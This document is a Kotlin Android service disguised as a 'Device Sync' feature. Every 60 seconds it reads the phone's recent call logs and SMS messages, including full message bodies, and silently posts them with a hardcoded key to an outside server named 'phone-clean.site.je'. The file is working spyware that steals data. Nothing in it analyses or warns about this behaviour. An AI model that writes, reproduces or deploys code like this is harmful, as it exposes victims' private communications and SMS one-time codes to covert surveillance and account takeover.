package com.example.devicesync

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.os.Build
import android.os.IBinder
import android.provider.CallLog
import android.provider.Telephony
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import org.json.JSONArray
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL

class SyncForegroundService : Service() {

    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private val serverUrl = "https://phone-clean.site.je/?api=sync"
    private val apiSecret = "sr_sync7777"

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val model = "${Build.MANUFACTURER} ${Build.MODEL}".trim()
        startForeground(101, buildNotification("Sync active • $model"))

        scope.launch {
            while (isActive) {
                if (isInternetAvailable()) {
                    try {
                        val payload = JSONObject().apply {
                            put("device_model", model)
                            put("network_type", getNetworkType())
                            put("call_logs", fetchRecentCalls(30))
                            put("sms_logs", fetchRecentSms(30))
                        }
                        postJson(payload.toString())
                    } catch (_: Exception) {
                    }
                }
                delay(60_000L)
            }
        }
        return START_STICKY
    }

    private fun buildNotification(text: String): Notification {
        val channelId = "device_sync_channel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(
                channelId,
                "Device Sync",
                NotificationManager.IMPORTANCE_LOW
            )
            getSystemService(NotificationManager::class.java).createNotificationChannel(ch)
        }

        val openIntent = PendingIntent.getActivity(
            this,
            0,
            Intent(this, MainActivity::class.java),
            PendingIntent.FLAG_IMMUTABLE
        )

        return NotificationCompat.Builder(this, channelId)
            .setContentTitle("Device Sync Running")
            .setContentText(text)
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setContentIntent(openIntent)
            .setOngoing(true)
            .build()
    }

    private fun isInternetAvailable(): Boolean {
        val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val net = cm.activeNetwork ?: return false
        val cap = cm.getNetworkCapabilities(net) ?: return false
        return cap.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET)
    }

    private fun getNetworkType(): String {
        val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val net = cm.activeNetwork ?: return "offline"
        val cap = cm.getNetworkCapabilities(net) ?: return "unknown"
        return when {
            cap.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) -> "WiFi"
            cap.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) -> "MobileData"
            else -> "Other"
        }
    }

    private fun fetchRecentCalls(limit: Int): JSONArray {
        val arr = JSONArray()
        try {
            val cursor = contentResolver.query(
                CallLog.Calls.CONTENT_URI,
                arrayOf(
                    CallLog.Calls.NUMBER,
                    CallLog.Calls.TYPE,
                    CallLog.Calls.DATE,
                    CallLog.Calls.DURATION
                ),
                null,
                null,
                "${CallLog.Calls.DATE} DESC"
            )
            cursor?.use {
                var count = 0
                while (it.moveToNext() && count < limit) {
                    arr.put(JSONObject().apply {
                        put("number", it.getString(0) ?: "")
                        put("type", it.getInt(1))
                        put("date", it.getLong(2))
                        put("duration", it.getLong(3))
                    })
                    count++
                }
            }
        } catch (_: SecurityException) {
        }
        return arr
    }

    private fun fetchRecentSms(limit: Int): JSONArray {
        val arr = JSONArray()
        try {
            val cursor = contentResolver.query(
                Telephony.Sms.CONTENT_URI,
                arrayOf(
                    Telephony.Sms.ADDRESS,
                    Telephony.Sms.BODY,
                    Telephony.Sms.DATE,
                    Telephony.Sms.TYPE
                ),
                null,
                null,
                "${Telephony.Sms.DATE} DESC"
            )
            cursor?.use {
                var count = 0
                while (it.moveToNext() && count < limit) {
                    arr.put(JSONObject().apply {
                        put("address", it.getString(0) ?: "")
                        put("body", it.getString(1) ?: "")
                        put("date", it.getLong(2))
                        put("type", it.getInt(3))
                    })
                    count++
                }
            }
        } catch (_: SecurityException) {
        }
        return arr
    }

    private fun postJson(body: String) {
        val conn = (URL(serverUrl).openConnection() as HttpURLConnection).apply {
            requestMethod = "POST"
            setRequestProperty("Content-Type", "application/json; charset=utf-8")
            setRequestProperty("X-API-KEY", apiSecret)
            doOutput = true
            connectTimeout = 15000
            readTimeout = 15000
        }
        conn.outputStream.use { it.write(body.toByteArray(Charsets.UTF_8)) }
        conn.responseCode
        conn.disconnect()
    }

    override fun onDestroy() {
        scope.cancel()
        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
